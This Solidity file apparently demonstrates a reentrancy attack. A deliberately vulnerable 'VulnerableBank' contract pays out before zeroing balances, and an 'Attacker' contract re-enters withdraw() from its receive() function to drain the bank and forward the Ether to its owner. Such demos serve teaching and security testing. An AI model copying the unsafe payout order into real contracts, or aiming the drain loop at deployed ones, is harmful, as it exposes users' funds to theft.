// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

contract VulnerableBank {
    mapping(address => uint256) public balance;

    function deposit() public payable {
        balance[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 amount = balance[msg.sender];
        require(amount > 0, "No balance");
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success);
        balance[msg.sender] = 0; 
    }

    receive() external payable {}
}

contract Attacker {
    VulnerableBank public target;
    address public owner;

    constructor(address payable _target) { 
        target = VulnerableBank(payable(_target));
        owner = msg.sender;
    }

    function attack() public payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance > 0) {
            target.withdraw();
        }
    }

    function collectFunds() public {
        payable(owner).transfer(address(this).balance);
    }
}
    